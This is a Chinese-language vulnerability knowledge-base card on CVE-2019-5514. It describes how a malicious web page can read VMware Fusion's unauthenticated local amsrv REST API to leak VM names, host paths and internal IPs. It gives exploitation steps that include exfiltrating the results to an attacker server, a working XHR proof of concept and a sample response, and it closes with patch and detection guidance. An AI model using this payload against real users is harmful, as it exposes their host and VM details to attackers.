---
id: web-generic-cors-vmware-fusion-amsrv-local-api-info-leak
title: VMware Fusion amsrv 本地 REST API 无鉴权：恶意网页经 XHR 读取 /api/internal/vms 泄露 VM 列表、宿主机路径与内网 IP（CVE-2019-5514）
type: scenario
domain: web
path: web/generic/cors
technique: vmware-fusion-amsrv-local-rest-api-cross-origin-info-leak
tags:
- web
- cors
- localhost
- rest-api
- info-leak
- vmware-fusion
- amsrv
- electron
- cve-2019-5514
cve:
- CVE-2019-5514
severity: medium
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-17'
affected_versions: VMware Fusion 11
verification:
  verified_by: V1341
  verified_at: '2026-12-17T01:37:07+08:00'
  notes: 已对照原文全文与图片核对：/api/internal/vms 返回字段、/api/vms/<id>/ip、XHR PoC 与原文一致；跨域可读原文以 PoC 为前提未贴 CORS 头，卡片已如实标注；affected_versions=VMware Fusion 11 见原文标题
url: /docs/web/generic/cors/web-generic-cors-vmware-fusion-amsrv-local-api-info-leak/
draft: false
kb_aliases:
- CVE-2019-5514
- VMware Fusion amsrv REST API
- /api/internal/vms
- localhost:8698 信息泄露
- VMware Fusion VM 信息泄露
- amsrv 未授权 API
---

## 一句话结论

VMware Fusion 的 `amsrv` 在 127.0.0.1:8698 上暴露无鉴权的内部 REST API，且不限制跨域来源；受害者访问恶意网页时，页面脚本用 XHR 直接 GET `http://localhost:8698/api/internal/vms` 就能读出 VM 的 id、名称、vmx/cachePath 路径与电源状态，进一步用 `/api/vms/<id>/ip` 拿到 VM 内网 IP，为后续 WebSocket 攻击（CVE-2019-5514）提供目标信息。

## 原理

- **服务与端口**：Fusion 的 Applications Menu 会拉起 `amsrv -D -p 8698`（8698 被占则顺延，vmrest 默认端口 8697），`amsrv` 对外提供 `ws://localhost:8698/ws` WebSocket 和 `http://localhost:8698/api/...` REST API，二者都没有身份认证。
- **跨域可读**：对普通网页来说 `http://localhost:8698` 是跨源目标，浏览器默认阻止页面读取响应；但原文 PoC 用 `XMLHttpRequest` 发 GET 并在 `status === 200` 时 `document.write(xhr.response)`，说明该 API 未对跨域来源做限制（响应可被任意页面读取）。原文未贴出响应头的具体 CORS 配置，但以页面能读到响应为前提。
- **泄露内容**：`GET /api/internal/vms` 返回 JSON 数组，每个元素包含 `id`、`processors`、`memory`、`path`（如 `/Users/<user>/VM/Windows 10 x64wHVCI.vmwarevm/Windows 10 x64.vmx`）、`cachePath`（`.../startMenu.plist`）、`powerState`。路径里含宿主机用户名、目录结构与 VM 名。
- **更多端点**：`GET /api/internal/vms/<vm.id>` 返回单台 VM 的详情；`GET /api/vms/<vm.id>/ip` 返回 VM 内网 IP（VM 加密或关机时失效）。
- **为什么可利用**：这些信息（VM 名称、宿主机路径、VM id、内网 IP）本身即敏感，同时能帮助攻击者在后续 WebSocket 链（`menu.refresh` / `menu.onAction` launchGuestApp）中确认目标 VM 与索引。

## 触发条件

- 受害者 macOS 主机运行 VMware Fusion，`amsrv` 监听在 127.0.0.1:8698（或其顺延端口）。
- 该版本尚未打 VMSA-2019-0005 补丁（未启用 token 认证）。
- 攻击者的网页被受害者浏览器访问，页面可向 `http://localhost:8698` 发 XHR/fetch 并读取响应（原文 PoC 显示可行）。

## 利用步骤

1. 在攻击页里对 `http://localhost:8698/api/internal/vms` 发起 GET（XHR/fetch）。
2. 读取返回的 JSON，得到每台 VM 的 `id`、`path`、`cachePath`、`powerState`，以及宿主机用户名与目录结构。
3. 对感兴趣 VM 请求 `http://localhost:8698/api/vms/<id>/ip` 获取其内网 IP；用 `/api/internal/vms/<id>` 获取单台详情。
4. 把结果外带（fetch/图片请求到攻击者服务器），或直接把 VM 名与索引交给后续 WebSocket `menu.onAction` 的 `selectedIndex`。
5. 若 8698 不通，考虑端口顺延（amsrv 从 8698 起探测空闲端口）。

## PoC

```html
<script>
var url = 'http://localhost:8698/api/internal/vms';
var xhr = new XMLHttpRequest();
xhr.open('GET', url, true);
xhr.responseType = 'text';
xhr.onload = function () {
  if (xhr.readyState === xhr.DONE) {
    if (xhr.status === 200) {
      console.log(xhr.response);
      document.write(xhr.response); // 真实攻击改为外带到攻击者服务器
    }
  }
};
xhr.send(null);
</script>
```

原文示例响应：

```json
[
  {
    "id": "XXXXXXXXXXXXXXXXXXXXXXXXXX",
    "processors": -1,
    "memory": -1,
    "path": "/Users/<user>/VM/Windows 10 x64wHVCI.vmwarevm/Windows 10 x64.vmx",
    "cachePath": "/Users/<user>/VM/Windows 10 x64wHVCI.vmwarevm/startMenu.plist",
    "powerState": "unknown"
  }
]
```

原文未在本库环境复跑。

## 变体与关联

- **关联 RCE 链**：同端口 WebSocket 无鉴权消息注入 → guest RCE，见 [[web-generic-websocket-vmware-fusion-amsrv-launchguestapp-guest-rce]]。
- **同型本地 API**：恶意网页跨域读取本机服务 API 的同类卡见 [[web-generic-cors-ollama-desktop-origin-wildcard-csrf]]、[[web-generic-cors-mlflow-dns-rebinding-missing-host-validation]]。
- **修复后**：VMSA-2019-0005 给 amsrv 加 token 认证，REST 请求需带 `?token=<token>`（每次启动随机生成），网页无 token 即被拒。

## 检测与防御

- 升级 VMware Fusion 到包含 VMSA-2019-0005 修复的版本，确认 REST 请求强制 `?token=`。
- `amsrv` 只监听 127.0.0.1 且校验 Origin；内部 API 增加认证，不复用无鉴权的本地端口。
- 检测：`amsrv` 收到来自浏览器/非 Applications Menu 客户端的 `/api/internal/vms` 请求；本机 8698 端口出现异常跨源 XHR；浏览器侧监控页面向 localhost:8698 的请求。
- 响应：升级 Fusion；检查是否已有 VM 被启动应用或创建快照（见 WebSocket 链卡）。
